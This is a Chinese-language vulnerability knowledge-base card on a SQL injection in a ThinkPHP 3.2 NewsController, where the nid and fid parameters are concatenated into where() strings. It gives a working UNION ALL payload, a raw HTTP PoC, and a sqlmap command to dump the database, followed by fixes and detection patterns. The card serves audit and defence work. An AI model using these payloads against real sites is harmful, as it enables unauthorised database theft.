---
id: web-generic-sqli-thinkphp32-newscontroller-nid-where-string-concat
title: ThinkPHP 3.2 交易系统 NewsController 前台 SQL 注入：I() 取 nid/fid 直拼 where 字符串，nid=8) 闭合括号 UNION ALL 回显
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-newscontroller-nid-where-string-concat
tags:
- php
- thinkphp
- thinkphp3
- sql-injection
- where-string
- union
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1366
  verified_at: '2026-12-18T15:56:22+08:00'
  notes: 已对照原文全文与 9 张图片核对：NewsController.class.php 中 newslist() 的 fid 拼 where('ncategory='.$fid) 与 where('fid='.$fid)、newsid() 的 nid 拼 where('nid='.$nid)、convention.php DEFAULT_FILTER='htmlspecialchars'（图 06）、THINK_VERSION 3.2.0（图 03）、原始 SQL 日志 SELECT * FROM wp_newsinfo WHERE ( nid=8) UNION ALL SELECT NULL, CONCAT(0x7,0x4,0x7), NULL, NULL, NULL, NULL-- test --- ) LIMIT 1（图 07）及 PoC/sqlmap 命令均与原文一致；6 列与第 2 列回显位、-- test --- 注释尾部 LIMIT 1 与日志一致。dedup --force 复核：与既有 web-generic-sqli-tpshop-mobile-index2-id-where-concat 同根因（ThinkPHP I() 直拼 where 字符串）但为不同应用/入口（News 控制器 nid/fid）且 payload 形态不同（8) 闭合括号 + UNION ALL 6 列，TPshop 为单引号 1064 + sqlmap 盲注），KB 已有 Hsycms prevnext 等同根因不同入口分卡先例，dedup_review 理由成立，保留。无来源 URL/作者/比赛名，domain=web 与 path 首段一致；原文仅写 ThinkPHP 3.2.0（来源版本），未声明受影响区间，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp32-newscontroller-nid-where-string-concat/
draft: false
kb_aliases:
- ThinkPHP 新闻控制器注入
- newsid nid 注入
- newslist fid 注入
- ThinkPHP where 字符串拼接
- I() htmlspecialchars 不过滤注入
---

## 一句话结论

ThinkPHP 3.2 交易系统的 `Home/News` 控制器把 `I('get.nid')`/`I('get.fid')` 直接字符串拼进 `where('nid='.$nid)`、`where('ncategory='.$fid)`，而 `I()` 默认过滤只是 `htmlspecialchars`（不转义 SQL）；前台 `newsid` 接口的 `nid` 可用 `8) UNION ALL SELECT ... -- test ---` 闭合 ThinkPHP 自动加的括号并注入，第 2 列 CONCAT 常量即可确认回显位，sqlmap 直接拖库。

## 原理

- **入口**：`Application\Home\Controller\NewsController.class.php` 的 `newslist()`（`$fid=I('get.fid'); M('newsinfo')->where('ncategory='.$fid)->order('nid desc')->select(); M('newsclass')->where('fid='.$fid)->find();`）与 `newsid()`（`$nid=I('get.nid'); M('newsinfo')->where('nid='.$nid)->find();`）。
- **I() 默认过滤不防注入**：`ThinkPHP\Conf\convention.php` 的 `DEFAULT_FILTER => 'htmlspecialchars'` 只把 `& " ' < >` 转 HTML 实体，防 XSS 但不动 SQL 关键字/括号/注释。
- **字符串 where 被当原始 SQL**：ThinkPHP 的 `where()` 传字符串时不做参数绑定，直接拼进条件；TP3.2 的 `select()/find()` 会把条件包成 `WHERE ( ... ) LIMIT 1`，所以数字上下文 `nid=8` 后注入需用 `)` 闭合该括号。
- **payload 结构**：`nid=8) UNION ALL SELECT NULL,CONCAT(0x7,0x4,0x7),NULL,NULL,NULL,NULL-- test ---` → 实际 SQL 为 `SELECT * FROM wp_newsinfo WHERE ( nid=8) UNION ALL SELECT NULL, CONCAT(0x7,0x4,0x7), NULL, NULL, NULL, NULL-- test --- ) LIMIT 1`；原查询 6 列，第 2 列为页面展示列（CONCAT 不可见字符用于验证回显位），末尾 `-- ` 注释剩余 `) LIMIT 1`。
- 同一文件 `newslist()` 的 `fid` 同样拼接进 `where('ncategory='.$fid)` 与 `where('fid='.$fid)`，是同一 sink 的另一个参数。

## 触发条件

- 目标为 ThinkPHP 3.2 应用（原文 3.2.0），前台 `Home/News/newsid`、`Home/News/newslist` 接口可达、无需登录；
- 参数经 `I('get.xxx')` 取得后直接字符串拼接进 `where()`（未 intval/未用数组条件）；
- MySQL 数据库，页面能回显或可盲注。

## 利用步骤

1. 访问 `index.php/Home/News/newsid.html?nid=8` 确认页面正常；加单引号观察报错/异常。
2. 用 `nid=8) UNION ALL SELECT NULL,CONCAT(0x7,0x4,0x7),NULL,NULL,NULL,NULL-- test ---` 验证注入与列数（6 列）及回显位。
3. 将 CONCAT 换成子查询（如 `CONCAT(0x7,database(),0x7)`、`group_concat(table_name)`）读库名表名。
4. 或直接 `python sqlmap.py -u "http://target/index.php/Home/News/newsid.html?nid=8" --dbs` 拖库。
5. `newslist` 的 `fid` 参数同理尝试。

## PoC

```http
GET /index.php/Home/News/newsid.html?nid=8)%20UNION%20ALL%20SELECT%20NULL,CONCAT(0x7,0x4,0x7),NULL,NULL,NULL,NULL--%20test%20--- HTTP/1.1
Host: target
```

```text
# 生成的 SQL（日志可见）
SELECT * FROM wp_newsinfo WHERE ( nid=8) UNION ALL SELECT NULL, CONCAT(0x7,0x4,0x7), NULL, NULL, NULL, NULL-- test --- ) LIMIT 1
```

```bash
python sqlmap.py -u "http://target/index.php/Home/News/newsid.html?nid=8" --dbs
```

## 变体与关联

- 变体：`newslist` 的 `fid` 参数同时拼进 `where('ncategory='.$fid)` 与 `where('fid='.$fid)`。
- 关联：ThinkPHP 字符串 where 注入其他入口（前列/prevnext、TPshop 前台 id 等）；`I()` 修饰符与 `htmlspecialchars` 过滤的审计。
- 边界：参数被 intval/`I('get.nid/d')` 强转、或改成数组条件/参数绑定时失效。

## 检测与防御

- 数字参数用 `I('get.nid/d')` 强制转换；where 条件改数组形式（`where(['nid'=>$nid])`）或参数绑定。
- 审计：全局搜 `where('...'.$` 的字符串拼接，尤其 `I('get.` 直接入 where。
- 检测：请求参数出现 `)`、`UNION`、`--`、`CONCAT(`；访问日志中 newsid/newslist 带异常参数。
